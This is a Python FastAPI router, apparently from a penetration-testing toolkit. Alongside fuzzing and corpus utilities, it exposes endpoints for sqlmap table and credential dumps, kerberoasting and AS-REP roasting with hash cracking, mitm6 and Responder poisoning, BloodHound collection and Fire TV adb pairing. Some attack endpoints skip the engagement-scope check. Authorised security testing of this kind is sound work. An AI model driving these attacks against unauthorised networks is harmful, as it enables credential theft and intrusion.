    host = (req.host or "127.0.0.1").strip() or "127.0.0.1"
    if sandbox_mode.enabled():
        result = sandbox_result()
    else:
        try:
            result = analyze(
                baseline=req.baseline,
                probes=req.probes,
                url=req.url,
                authed_marker=req.authed_marker,
                privileged_marker=req.privileged_marker,
            )
        except ValueError as exc:
            raise HTTPException(status_code=400, detail=str(exc)) from exc
    ingested = 0
    skipped: list[str] = []
    if req.engagement_id:
        from routers.engagement import get_store
        from services.engagement import ScopeError

        store = get_store()
        if not store.get_engagement(req.engagement_id):
            raise HTTPException(status_code=404, detail="engagement not found")
        for entry in to_vuln_ledger(host, result):
            try:
                ingested += store.record_vuln(req.engagement_id, entry["host"], entry)
            except ScopeError:
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
    return SessionFuzzResult(
        **{
            **result,
            "ingested": ingested,
            "skipped_out_of_scope": skipped,
        }
    )


@router.post("/rate_fuzz", response_model=RateFuzzResult)
def run_rate_fuzz(req: RateFuzzRequest) -> RateFuzzResult:
    """Characterize one endpoint's throttling, politely (bounded GETs).

    Every 429 / Retry-After is honored with backoff + jitter and
    logged to the timeline. With `engagement_id`, an absent throttle
    ledgers as a brute-forceability note (CWE-799) on the URL host;
    honored throttles are INFO and never ledgered. Sandbox returns a
    canned characterization.
    """
    from services import sandbox as sandbox_mode
    from services.ratefuzz import probe_rate_limit, sandbox_result, to_ledger

    target = (req.url or "").strip()
    if not target.startswith(("http://", "https://")):
        raise HTTPException(
            status_code=400, detail="url must be an http(s) URL you own"
        )
    if sandbox_mode.enabled():
        result = sandbox_result(target)
    else:
        result = probe_rate_limit(
            target,
            requests=req.requests,
            timeout=req.timeout,
            max_backoff=req.max_backoff,
        )
    host = urllib.parse.urlsplit(result.get("url", "")).hostname or ""
    ingested = 0
    skipped: list[str] = []
    if req.engagement_id:
        from routers.engagement import get_store
        from services.engagement import ScopeError

        store = get_store()
        if not store.get_engagement(req.engagement_id):
            raise HTTPException(status_code=404, detail="engagement not found")
        for entry in to_ledger(
            host, result.get("url", ""), result.get("findings") or []
        ):
            try:
                ingested += store.record_vuln(req.engagement_id, entry["host"], entry)
            except ScopeError:
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
            except ValueError:
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
    return RateFuzzResult(
        **{
            **result,
            "ingested": ingested,
            "skipped_out_of_scope": skipped,
        }
    )


@router.get("/fuzz-profiles")
def fuzz_profiles_list() -> dict[str, Any]:
    """List saved auth presets (key names only — values never leave the server)."""
    from services.fuzz_profiles import list_profiles

    return list_profiles()


@router.post("/fuzz-profiles", response_model=FuzzProfile)
def fuzz_profiles_save(req: FuzzProfileSave) -> FuzzProfile:
    """Create or replace a named auth preset."""
    from services.fuzz_profiles import save_profile

    try:
        return FuzzProfile(**save_profile(req.name, req.headers, req.cookies))
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc


@router.delete("/fuzz-profiles/{name}")
def fuzz_profiles_delete(name: str) -> dict[str, Any]:
    """Delete a named auth preset."""
    from services.fuzz_profiles import delete_profile

    try:
        if not delete_profile(name):
            raise HTTPException(status_code=404, detail="profile not found")
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return {"deleted": name}


@router.post("/stateful_fuzz", response_model=StatefulFuzzResult)
def run_stateful_fuzz(req: StatefulFuzzRequest) -> StatefulFuzzResult:
    """LAB-ONLY: login, then fuzz one authed flow step per iteration.

    Synchronous and bounded (default 30 iterations). Only the
    operator's login + flow URLs are ever requested. `engagement_id`
    ledgers crash signals (not session-loss notes) as vulns on the
    flow host (scope-enforced). Sandbox returns canned candidates.
    """
    from services import sandbox as sandbox_mode
    from services.stateful_fuzz import fuzz_flow, sandbox_result, to_ledger

    login_url = (req.login_url or "").strip()
    if not login_url.startswith(("http://", "https://")):
        raise HTTPException(
            status_code=400, detail="login_url must be an http(s) URL you own"
        )
    if not req.flow:
        raise HTTPException(status_code=400, detail="flow steps required")
    try:
        from services.fuzz_profiles import resolve_auth

        auth = resolve_auth(req.profile, req.login_headers, None)
    except ValueError as exc:
        raise HTTPException(status_code=404, detail=str(exc)) from exc
    login_headers = auth["headers"]
    if sandbox_mode.enabled():
        first = ""
        for step in req.flow:
            if isinstance(step, dict) and str(step.get("url") or "").strip():
                first = str(step["url"]).strip()
                break
        result = sandbox_result(first or req.login_url)
        host = urllib.parse.urlsplit(result.get("url", "")).hostname or "127.0.0.1"
    else:
        try:
            result = fuzz_flow(
                req.login_url,
                login_body=req.login_body,
                login_headers=login_headers,
                login_method=req.login_method,
                session_json_field=req.session_json_field or "",
                authed_marker=req.authed_marker or "",
                steps=req.flow,
                iterations=req.iterations,
                timeout=req.timeout,
                preset_cookies=auth["cookies"],
            )
        except ValueError as exc:
            raise HTTPException(status_code=400, detail=str(exc)) from exc
        host = ""
        for step in req.flow:
            if isinstance(step, dict) and step.get("url"):
                host = urllib.parse.urlsplit(str(step["url"])).hostname or ""
                if host:
                    break
        host = host or "127.0.0.1"
    ingested = 0
    skipped: list[str] = []
    if req.engagement_id:
        from routers.engagement import get_store
        from services.engagement import ScopeError

        store = get_store()
        if not store.get_engagement(req.engagement_id):
            raise HTTPException(status_code=404, detail="engagement not found")
        for entry in to_ledger(host, host, result.get("candidates") or []):
            try:
                ingested += store.record_vuln(req.engagement_id, entry["host"], entry)
            except ScopeError:
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
            except ValueError:
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
    return StatefulFuzzResult(
        **{
            **result,
            "ingested": ingested,
            "skipped_out_of_scope": skipped,
        }
    )


@router.post("/fuzz/shard", response_model=ShardFuzzResult)
def run_shard_fuzz(req: ShardFuzzRequest) -> ShardFuzzResult:
    """LAB-ONLY: fuzz with N workers over disjoint slices, one merged registry.

    Synchronous and bounded (max 8 workers × 2000 iterations each).
    Only the operator's target is ever requested. Sandbox returns a
    canned merged run.
    """
    from services import sandbox as sandbox_mode
    from services.fuzz_shard import run_shard, sandbox_result

    host = (req.host or req.target or "").strip()
    if not host:
        raise HTTPException(status_code=400, detail="no target")
    port = req.port or (443 if req.scheme == "https" else 80)
    if sandbox_mode.enabled():
        return ShardFuzzResult(**sandbox_result(host))
    try:
        result = run_shard(
            host,
            port,
            scheme=req.scheme,
            workers=req.workers,
            iterations=req.iterations,
            seed=req.seed,
            timeout=req.timeout,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return ShardFuzzResult(**result)


@router.post("/fuzz/afl", response_model=AflRunResult)
def run_afl_handoff(req: AflRunRequest) -> AflRunResult:
    """Offline AFL++ handoff: harness plan, stats parse, crash dedup.

    Renders a persistent-mode harness with compile/run argv, normalises a
    pasted `fuzzer_stats` file and folds supplied crash traces through the
    existing CrashRegistry. Nothing is compiled, executed, read from disk or
    sent over the network; sandbox returns canned stats when none are given.
    """
    from services import sandbox as sandbox_mode
    from services.afl_runner import plan, sandbox_result

    target = (req.target or "").strip()
    if not target:
        raise HTTPException(status_code=400, detail="target required")
    try:
        stats_given = bool((req.stats or "").strip())
        if sandbox_mode.enabled() and not stats_given and not req.crashes:
            result = sandbox_result(
                target,
                iterations=req.iterations,
                sanitizer=req.sanitizer,
            )
        else:
            result = plan(
                target,
                stats=req.stats,
                crashes=req.crashes,
                iterations=req.iterations,
                sanitizer=req.sanitizer,
                host=req.host,
                service=req.service,
                port=req.port,
                vector=req.vector,
            )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return AflRunResult(**result)


@router.get("/corpus")
def corpus_list() -> dict[str, Any]:
    """List the shared corpus (newest first)."""
    from services.corpus import list_entries

    return list_entries()


@router.post("/corpus", response_model=CorpusEntry)
def corpus_add(req: CorpusAddRequest) -> CorpusEntry:
    """Add one seed (base64 bytes or text); identical bytes dedup."""
    import base64 as b64lib

    from services.corpus import add_entry

    raw = req.data_b64 if req.data_b64 is not None else req.data
    if raw is None or (isinstance(raw, str) and not raw):
        raise HTTPException(status_code=400, detail="data_b64 or data required")
    try:
        data = (
            b64lib.b64decode(raw, validate=True)
            if req.data_b64 is not None
            else str(raw).encode("utf-8")
        )
    except (ValueError, TypeError) as exc:
        raise HTTPException(status_code=400, detail=f"bad data: {exc}") from exc
    try:
        return CorpusEntry(
            **add_entry(data, name=req.name, source=req.source, tags=req.tags)
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc


@router.post("/corpus/import")
def corpus_import(req: CorpusImportRequest) -> dict[str, Any]:
    """Import many seeds; per-item errors are reported, not fatal."""
    from services.corpus import import_bytes_batch

    if not req.items:
        raise HTTPException(status_code=400, detail="items required")
    return import_bytes_batch(req.items, source=req.source)


@router.post("/corpus/diff")
def corpus_diff(req: CorpusDiffRequest) -> dict[str, Any]:
    """Offline diff of two corpus manifests (seed bytes are never read).

    `after` defaults to the live corpus manifest, so a saved baseline is
    enough to show seed growth between campaign runs.
    """
    from services.corpus import list_entries
    from services.corpus_diff import diff_manifests

    if req.before is None and req.after is None:
        raise HTTPException(status_code=400, detail="before or after manifest required")
    after = req.after if req.after is not None else list_entries()
    try:
        return diff_manifests(req.before, after)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc


@router.post("/corpus/diff/digest")
def corpus_diff_digest(req: CorpusDiffRequest) -> dict[str, Any]:
    """Offline Markdown digest of a corpus manifest diff (no seed bytes read).

    Same inputs as ``POST /api/corpus/diff``, but returns a short Markdown
    report (per-side entries/bytes, added/removed/resized rows, duplicates and
    skipped rows) so seed growth can be pasted straight into a write-up.
    """
    from services.corpus import list_entries
    from services.corpus_diff import DIGEST_FILENAME, diff_manifests, render_digest

    if req.before is None and req.after is None:
        raise HTTPException(status_code=400, detail="before or after manifest required")
    after = req.after if req.after is not None else list_entries()
    try:
        report = diff_manifests(req.before, after)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return {
        "markdown": render_digest(report),
        "filename": DIGEST_FILENAME,
        "changed": report["changed"],
        "count_delta": report["count_delta"],
        "bytes_delta": report["bytes_delta"],
    }


@router.post("/corpus/retention")
def corpus_retention(req: CorpusRetentionRequest) -> dict[str, Any]:
    """Offline, read-only keep/drop plan for a corpus manifest (no deletes).

    Takes a `GET /api/corpus` manifest (defaults to the live corpus) plus
    `max_entries`/`max_bytes` caps and returns the deterministic keep/drop plan
    in the requested eviction order (`oldest` keeps newest; `newest` keeps
    oldest). Byte overflow is named per dropped row and in `over_cap`. Seed
    bytes are never read and nothing is removed.
    """
    from services.corpus import list_entries
    from services.corpus_retention import plan_retention

    if req.max_entries is None and req.max_bytes is None:
        raise HTTPException(status_code=400, detail="max_entries or max_bytes required")
    manifest = req.manifest if req.manifest is not None else list_entries()
    try:
        return plan_retention(
            manifest,
            max_entries=req.max_entries,
            max_bytes=req.max_bytes,
            order=req.order,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc


@router.post("/corpus/retention/digest")
def corpus_retention_digest(req: CorpusRetentionRequest) -> dict[str, Any]:
    """Offline Markdown digest of a corpus retention plan (no seed bytes read).

    Same inputs as ``POST /api/corpus/retention``, but returns a short Markdown
    keep/drop report (caps, overage, bytes freed and bounded drop rows) so a
    prune decision can be attached to a write-up without re-reading the JSON
    envelope. Nothing is deleted and no seed bytes are read.
    """
    from services.corpus import list_entries
    from services.corpus_retention import (
        RETENTION_DIGEST_FILENAME,
        plan_retention,
        render_digest,
    )

    if req.max_entries is None and req.max_bytes is None:
        raise HTTPException(status_code=400, detail="max_entries or max_bytes required")
    manifest = req.manifest if req.manifest is not None else list_entries()
    try:
        plan = plan_retention(
            manifest,
            max_entries=req.max_entries,
            max_bytes=req.max_bytes,
            order=req.order,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return {
        "markdown": render_digest(plan),
        "filename": RETENTION_DIGEST_FILENAME,
        "changed": plan["changed"],
        "freed_bytes": plan["freed_bytes"],
        "dropped_count": plan["dropped"]["count"],
        "kept_count": plan["kept"]["count"],
    }


@router.get("/corpus/{sha}")
def corpus_get(sha: str) -> Any:
    """Download one raw seed by SHA-256."""
    from fastapi.responses import Response
    from services.corpus import read_bytes

    try:
        data = read_bytes(sha)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    if data is None:
        raise HTTPException(status_code=404, detail="corpus entry not found")
    return Response(content=data, media_type="application/octet-stream")


@router.delete("/corpus/{sha}")
def corpus_delete(sha: str) -> dict[str, Any]:
    """Remove one seed and its sidecar."""
    from services.corpus import delete_entry

    try:
        if not delete_entry(sha):
            raise HTTPException(status_code=404, detail="corpus entry not found")
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return {"deleted": sha}


@router.post("/pcap/seeds", response_model=PcapSeedResult)
def pcap_seeds(req: PcapSeedRequest) -> PcapSeedResult:
    """Turn a pasted pcap into deterministic fuzz seeds (Backlog #60).

    Parses classic pcap offline (Ethernet/802.1Q, Linux SLL or raw IPv4/TCP),
    reassembles each directed flow in sequence order and returns one deduped
    seed per unique payload. `replay: true` sends one chosen seed verbatim over
    TCP to `replay_host:replay_port` and records a bounded response excerpt;
    it is explicit, lab-only and disabled in sandbox mode.
    """
    import base64 as b64lib

    from services import sandbox as sandbox_mode
    from services.pcap_seeds import (
        load_source,
        parse_pcap,
        replay_flow,
        sandbox_result,
    )

    try:
        parsed = parse_pcap(load_source(req.pcap_b64))
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    result: dict[str, Any] = sandbox_result() if sandbox_mode.enabled() else parsed
    if not req.replay:
        result["replay"] = None
        return PcapSeedResult(**result)
    if not req.replay_host.strip():
        raise HTTPException(status_code=400, detail="replay_host required")
    if req.replay_port is None:
        raise HTTPException(status_code=400, detail="replay_port required")
    seeds = result.get("seeds") or []
    chosen: dict[str, Any] | None = None
    if req.seed_sha:
        chosen = next(
            (seed for seed in seeds if seed.get("sha256") == req.seed_sha), None
        )
        if chosen is None:
            raise HTTPException(status_code=404, detail="seed not found")
    elif seeds:
        chosen = seeds[0]
    if chosen is None:
        raise HTTPException(status_code=400, detail="no TCP payload seeds to replay")
    if not result.get("sandbox"):
        try:
            payload = b64lib.b64decode(chosen["seed_b64"], validate=True)
            result["replay"] = replay_flow(
                req.replay_host, req.replay_port, payload, req.timeout
            )
        except (ValueError, TypeError) as exc:
            raise HTTPException(status_code=400, detail=str(exc)) from exc
    return PcapSeedResult(**result)


@router.post("/ws/fuzz", response_model=WebSocketFuzzResult)
def websocket_fuzz(req: WebSocketFuzzRequest) -> WebSocketFuzzResult:
    """Build deterministic WebSocket frame mutations (Backlog #52).

    The plan is fully offline: a supplied payload becomes masked client
    frames for bit flips, length boundaries, control-frame/opcode/RSV
    violations, fragmentation, invalid UTF-8, lying/truncated lengths, an
    unmasked frame and a large data frame. `replay: true` explicitly upgrades
    one connection per case at `url` and records bounded response metadata;
    it never runs in sandbox mode and never contacts anything else.
    """
    from services import sandbox as sandbox_mode
    from services.websocket_fuzz import build_plan, replay_cases, sandbox_result

    try:
        plan = build_plan(req.payload, req.mutations, max_cases=req.max_cases)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    result: dict[str, Any] = sandbox_result() if sandbox_mode.enabled() else plan
    if not req.replay:
        result["replay"] = None
        return WebSocketFuzzResult(**result)
    if not (req.url or "").strip():
        raise HTTPException(status_code=400, detail="url required for replay")
    if result.get("sandbox"):
        result["replay"] = {
            "url": req.url,
            "sent": 0,
            "outcomes": {},
            "note": "sandbox: canned result, no frames sent",
        }
        return WebSocketFuzzResult(**result)
    try:
        result["replay"] = replay_cases(
            req.url or "",
            result.get("cases") or [],
            headers=req.headers,
            timeout=req.timeout,
            max_cases=req.max_replay,
        )
    except (ValueError, TypeError) as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return WebSocketFuzzResult(**result)


@router.get("/nuclei/templates")
def nuclei_templates() -> dict[str, Any]:
    """The offline nuclei template bundle (no network fetch)."""
    from services.nuclei import bundle_dir, bundle_templates

    bdir = bundle_dir()
    return {
        "bundle": str(bdir) if bdir else None,
        "templates": bundle_templates(),
        "count": len(bundle_templates()),
        "offline_ready": bdir is not None,
    }


@router.post("/sqlmap", response_model=SqlmapResult)
def sqlmap_scan_api(req: SqlmapRequest) -> SqlmapResult:
    """Automated SQL injection detection and exploitation."""
    from services.sqlmap import sqlmap_scan

    return SqlmapResult(**sqlmap_scan(req.url, **req.options))


@router.get("/sqlmap/tampers")
def sqlmap_tampers() -> dict[str, Any]:
    """Curated tamper-script checklist (nothing runs implicitly)."""
    from services.sqlmap_flow import TAMPERS

    return {"tampers": TAMPERS, "count": len(TAMPERS)}


@router.post("/sqlmap/tamper", response_model=SqlmapResult)
def sqlmap_tamper_api(req: SqlmapTamperRequest) -> SqlmapResult:
    """Explicit tamper-aware scan (validates tamper names first)."""
    from services import sandbox as sandbox_mode
    from services.sqlmap_flow import TAMPERS, run_tamper_scan

    unknown = [tamper for tamper in req.tampers if tamper not in TAMPERS]
    if unknown:
        raise HTTPException(
            status_code=400, detail=f"unknown tamper script(s): {', '.join(unknown)}"
        )
    if sandbox_mode.enabled():
        return SqlmapResult(url=req.url, success=True)
    try:
        out = run_tamper_scan(req.url, req.tampers, **req.options)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return SqlmapResult(url=req.url, findings=[], **out)


@router.post("/sqlmap/dump", response_model=SqlmapDumpResult)
def sqlmap_dump_api(req: SqlmapDumpRequest) -> SqlmapDumpResult:
    """Explicit dump: parse tables → ledger flags + UNVERIFIED creds.

    Creds are recorded unverified (propagation ignores them); flags go
    to the flag ledger. Host-scoped; out-of-scope hosts are skipped.
    """
    from services import sandbox as sandbox_mode
    from services.sqlmap_flow import (
        TAMPERS,
        dump_tables,
        extract_creds,
        extract_flags,
        ledger,
        sandbox_dump,
    )

    unknown = [tamper for tamper in req.tampers if tamper not in TAMPERS]
    if unknown:
        raise HTTPException(
            status_code=400, detail=f"unknown tamper script(s): {', '.join(unknown)}"
        )
    if sandbox_mode.enabled():
        dumped = sandbox_dump()
        tables = dumped["tables"]
        stdout, success = dumped["stdout"], True
    else:
        try:
            out = dump_tables(
                req.url,
                tampers=req.tampers,
                database=req.database,
                tables=req.tables,
                timeout=req.timeout,
            )
        except ValueError as exc:
            raise HTTPException(status_code=400, detail=str(exc)) from exc
        tables = out["tables"]
        stdout, success = out.get("stdout", ""), bool(out.get("success"))

    ingested: dict[str, int] = {"flags": 0, "credentials": 0}
    skipped: list[str] = []
    if req.engagement_id and tables:
        import urllib.parse

        from routers.engagement import get_store

        store = get_store()
        if not store.get_engagement(req.engagement_id):
            raise HTTPException(status_code=404, detail="engagement not found")
        host = (req.host or "").strip() or (
            urllib.parse.urlsplit(req.url).hostname or ""
        )
        if not host or not store.in_scope(req.engagement_id, host):
            skipped.append(host or req.url)
        else:
            try:
                res = ledger(store, req.engagement_id, host, tables)
            except ValueError as exc:
                raise HTTPException(status_code=404, detail=str(exc)) from exc
            ingested = {
                "flags": res["flags"],
                "credentials": res["credentials"],
            }

    return SqlmapDumpResult(
        url=req.url,
        tables=tables,
        flags=[flag["value"] for flag in extract_flags(tables)],
        credentials=extract_creds(tables),
        ingested=ingested,
        skipped_out_of_scope=skipped,
        stdout=stdout[:4000],
        success=success,
        sandbox=sandbox_mode.enabled(),
    )


@router.post("/ad/bloodhound")
def ad_bloodhound_collect(req: ADBloodhoundRequest) -> dict[str, Any]:
    """Collect AD data with BloodHound.py."""
    from services.ad_tools import bloodhound_collect

    return bloodhound_collect(req.domain, req.username, req.password, **req.options)


@router.post("/ad/mitm6")
def ad_mitm6_attack(req: ADMitm6Request) -> dict[str, Any]:
    """IPv6 MITM attack with mitm6."""
    from services.ad_tools import mitm6_attack

    return mitm6_attack(req.interface, **req.options)


@router.post("/kerberos/asrep", response_model=KerberosRoastResult)
def kerberos_asrep(req: KerberosRoastRequest) -> KerberosRoastResult:
    """AS-REP roast: request hashes for no-preauth users (explicit, opt-in)."""
    from services import sandbox as sandbox_mode
    from services.kerberos import KerberosService, crack_hashes, sandbox_hashes

    if sandbox_mode.enabled():
        result = sandbox_hashes("asrep")
        kind = "asrep"
    else:
        kind = "asrep"
        result = KerberosService().asrep_roast(
            req.domain, dc_ip=req.dc_ip, users=req.users
        )
    cracked: list[dict[str, Any]] = []
    if req.crack and result.get("hashes") and not sandbox_mode.enabled():
        cracked = crack_hashes(
            result["hashes"], kind, wordlist=req.wordlist, max_time=req.max_time
        ).get("cracked", [])
    return KerberosRoastResult(**{**result, "kind": kind, "cracked": cracked})


@router.post("/kerberos/kerberoast", response_model=KerberosRoastResult)
def kerberos_kerberoast(req: KerberosRoastRequest) -> KerberosRoastResult:
    """Kerberoast: request service-ticket hashes (explicit, opt-in)."""
    from fastapi import HTTPException
    from services import sandbox as sandbox_mode
    from services.kerberos import KerberosService, crack_hashes, sandbox_hashes

    if not req.user and not sandbox_mode.enabled():
        raise HTTPException(status_code=400, detail="user required")
    if sandbox_mode.enabled():
        result = sandbox_hashes("kerberoast")
        kind = "kerberoast"
    else:
        kind = "kerberoast"
        result = KerberosService().kerberoast(
            req.domain, req.user or "", req.password or "", dc_ip=req.dc_ip
        )
    cracked = []
    if req.crack and result.get("hashes") and not sandbox_mode.enabled():
        cracked = crack_hashes(
            result["hashes"],
            "kerberoast",
            wordlist=req.wordlist,
            max_time=req.max_time,
        ).get("cracked", [])
    return KerberosRoastResult(**{**result, "kind": kind, "cracked": cracked})


@router.post("/ad/responder")
def ad_responder_attack(req: ADResponderRequest) -> dict[str, Any]:
    """NTLM/LLMNR/NBNS poisoning with Responder."""
    from services.ad_tools import responder_attack

    return responder_attack(req.interface, **req.options)


@router.post("/lateral")
def lateral_movement(req: LateralRequest) -> dict[str, Any]:
    """Map local interfaces and routes for pivot planning (read-only)."""
    from services.lateral import LateralMovement

    return LateralMovement().discover_network(req.cidr)


@router.post("/smb/shares", response_model=SmbSharesResult)
def smb_shares_enum(req: SmbSharesRequest) -> SmbSharesResult:
    """Read-only SMB share inventory (null session default, opt-in).

    `engagement_id` records shares per host (scope-enforced ledger, also
    surfaced in the asset-graph payload).
    """
    from services import sandbox as sandbox_mode
    from services.smb_shares import enumerate_shares, sandbox_shares

    if sandbox_mode.enabled():
        result = sandbox_shares(req.target)
    else:
        result = enumerate_shares(req.target, user=req.user, password=req.password)
    ingested = 0
    skipped: list[str] = []
    if req.engagement_id:
        from routers.engagement import get_store
        from services.engagement import ScopeError

        store = get_store()
        if not store.get_engagement(req.engagement_id):
            from fastapi import HTTPException

            raise HTTPException(status_code=404, detail="engagement not found")
        try:
            for share in result.get("shares", []):
                ingested += store.record_share(req.engagement_id, req.target, share)
        except ScopeError:
            skipped.append(req.target)
    return SmbSharesResult(
        **{
            **result,
            "target": req.target,
            "ingested": ingested,
            "skipped_out_of_scope": skipped,
        }
    )


@router.post("/smb/shares/delta")
def smb_shares_delta(req: SmbSharesDeltaRequest) -> dict[str, Any]:
    """Offline diff of two stored SMB share-ledger snapshots (nothing stored).

    Reports added, removed and access-changed shares (normalized read/write
    flags) with bounded rows. No engagement store, clock, network or
    credential material is involved.
    """
    from services.smb_shares import diff_shares

    try:
        return diff_shares(req.before, req.after)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc


@router.post("/smb/shares/delta/digest")
def smb_shares_delta_digest(req: SmbSharesDeltaRequest) -> dict[str, Any]:
    """Offline Markdown digest of a share-ledger delta (nothing is stored).

    Same inputs as ``POST /api/smb/shares/delta``, but returns a bounded,
    pastable Markdown retest handoff (per-side counts, added/removed and
    access-changed tables, duplicates and skipped rows). No engagement store,
    clock, network or credential material is involved.
    """
    from services.smb_shares import (
        DELTA_DIGEST_FILENAME,
        diff_shares,
        render_delta_digest,
    )

    try:
        report = diff_shares(req.before, req.after)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return {
        "fmt": "md",
        "markdown": render_delta_digest(report),
        "filename": DELTA_DIGEST_FILENAME,
        "changed": report["changed"],
        "before_shares": report["before"]["shares"],
        "after_shares": report["after"]["shares"],
        "count_delta": report["count_delta"],
        "added_count": report["added_count"],
        "removed_count": report["removed_count"],
        "access_changed_count": report["access_changed_count"],
        "unchanged_count": report["unchanged_count"],
        "returned": report["returned"],
        "truncated": report["truncated"],
        "error_count": report["error_count"],
        "read_only": True,
    }


def _snmp_host(host: str) -> str:
    return (host or "127.0.0.1").strip()[:100] or "127.0.0.1"


@router.post("/snmp/audit", response_model=SnmpAuditResult)
def snmp_audit_api(req: SnmpAuditRequest) -> SnmpAuditResult:
    """Audit supplied SNMP communities and numeric walk rows.

    Offline: nothing is sent to ``host``. Factory community names are
    reported; every other community, username and varbind value is dropped.
    ``engagement_id`` ledgers findings on ``host`` (scope-enforced). Sandbox
    returns a canned result. An empty body is accepted only in sandbox.
    """
    from services import sandbox as sandbox_mode
    from services.snmp_audit import (
        analyze,
        is_blank,
        normalize_observations,
        sandbox_result,
        to_ledger,
    )

    host = _snmp_host(req.host)
    try:
        if is_blank(req.observations):
            if not sandbox_mode.enabled():
                raise ValueError("observations required")
            result = sandbox_result()
        else:
            normalize_observations(req.observations)
            result = (
                sandbox_result()
                if sandbox_mode.enabled()
                else analyze(req.observations)
            )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    ingested = 0
    skipped: list[str] = []
    if req.engagement_id:
        from routers.engagement import get_store
        from services.engagement import ScopeError

        store = get_store()
        if not store.get_engagement(req.engagement_id):
            raise HTTPException(status_code=404, detail="engagement not found")
        for entry in to_ledger(host, result):
            try:
                ingested += store.record_vuln(req.engagement_id, entry["host"], entry)
            except ScopeError:
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
    return SnmpAuditResult(
        **{
            **result,
            "host": host,
            "port": req.port,
            "ingested": ingested,
            "skipped_out_of_scope": skipped,
        }
    )


@router.post("/db_interrogate")
def db_interrogate(req: DBInterrogateRequest) -> dict[str, Any]:
    """Enumerate local APIs and flag-shaped strings from DBs/configs."""
    from services.db_interrogate import DBInterrogate

    return DBInterrogate().interrogate_all(req.target)


# Fire TV / Android TV toolkit (opt-in; a scan never touches a TV).
def _firetv_target(req: FireTVRequest) -> str:
    if not (req.target or "").strip():
        raise HTTPException(status_code=400, detail="target required")
    return req.target.strip()


@router.post("/firetv/recon", response_model=FireTVResult)
def firetv_recon(req: FireTVRequest) -> FireTVResult:
    """Read-only Fire TV fingerprint: ports + eureka + ADB auth state."""
    from services.firetv import FireTVService

    out = FireTVService().recon(_firetv_target(req))
    return FireTVResult(target=req.target, action="recon", **_firetv_wrap(out))


@router.post("/firetv/mdns", response_model=FireTVResult)
def firetv_mdns(req: FireTVRequest) -> FireTVResult:
    """Listen for Fire TV mDNS announcements (no target needed)."""
    from services import sandbox as sandbox_mode
    from services.firetv import mdns_discover
    from services.zeroconf_map import persist, sandbox_devices

    if sandbox_mode.enabled():
        devices = sandbox_devices("mdns")
        out = {"success": True, "devices": devices, "sandbox": True}
    else:
        out = mdns_discover(queries=req.queries)
    persisted: dict[str, Any] = {"recorded": 0, "skipped_out_of_scope": []}
    if req.engagement_id and out.get("success"):
        from routers.engagement import get_store

        store = get_store()
        if not store.get_engagement(req.engagement_id):
            raise HTTPException(status_code=404, detail="engagement not found")
        persisted = persist(store, req.engagement_id, out.get("devices", []), "mdns")
    ok = bool(out.get("success"))
    return FireTVResult(
        target="multicast",
        action="mdns",
        success=ok,
        output=f"{len(out.get('devices', []))} device(s), {persisted['recorded']} in ledger",
        detail={**out, "ledger": persisted},
        error=None if ok else out.get("error"),
    )


@router.post("/firetv/ssdp", response_model=FireTVResult)
def firetv_ssdp(req: FireTVRequest | None = None) -> FireTVResult:
    """UPnP/SSDP discovery sweep (no target needed)."""
    from services import sandbox as sandbox_mode
    from services.firetv import ssdp_discover
    from services.zeroconf_map import persist, sandbox_devices

    engagement_id = (req.engagement_id if req else None) or None
    if sandbox_mode.enabled():
        devices = sandbox_devices("ssdp")
        out = {"success": True, "devices": devices, "sandbox": True}
    else:
        out = ssdp_discover()
    persisted: dict[str, Any] = {"recorded": 0, "skipped_out_of_scope": []}
    if engagement_id and out.get("success"):
        from routers.engagement import get_store

        store = get_store()
        if not store.get_engagement(engagement_id):
            raise HTTPException(status_code=404, detail="engagement not found")
        persisted = persist(store, engagement_id, out.get("devices", []), "ssdp")
    ok = bool(out.get("success"))
    return FireTVResult(
        target="multicast",
        action="ssdp",
        success=ok,
        output=f"{len(out.get('devices', []))} device(s), {persisted['recorded']} in ledger",
        detail={**out, "ledger": persisted},
        error=None if ok else out.get("error"),
    )


@router.post("/firetv/connect", response_model=FireTVResult)
def firetv_connect(req: FireTVRequest) -> FireTVResult:
    """`adb connect`: prompts the TV's on-screen pairing dialog (harmless)."""
    from services.firetv import FireTVService

    out = FireTVService().connect(_firetv_target(req), req.port)
    return FireTVResult(target=req.target, action="connect", **_firetv_wrap(out))


@router.post("/firetv/disconnect", response_model=FireTVResult)
def firetv_disconnect(req: FireTVRequest) -> FireTVResult:
    """Drop the adb connection to the target."""
    from services.firetv import FireTVService

    out = FireTVService().disconnect(_firetv_target(req), req.port)
    return FireTVResult(target=req.target, action="disconnect", **_firetv_wrap(out))


@router.post("/firetv/pair", response_model=FireTVResult)
def firetv_pair(req: FireTVRequest) -> FireTVResult:
    """Pair with wireless debugging using the TV's on-screen 6-digit code."""
    if not req.code:
        raise HTTPException(status_code=400, detail="code required")
    from services.firetv import FireTVService

    out = FireTVService().pair(_firetv_target(req), req.code, req.port)
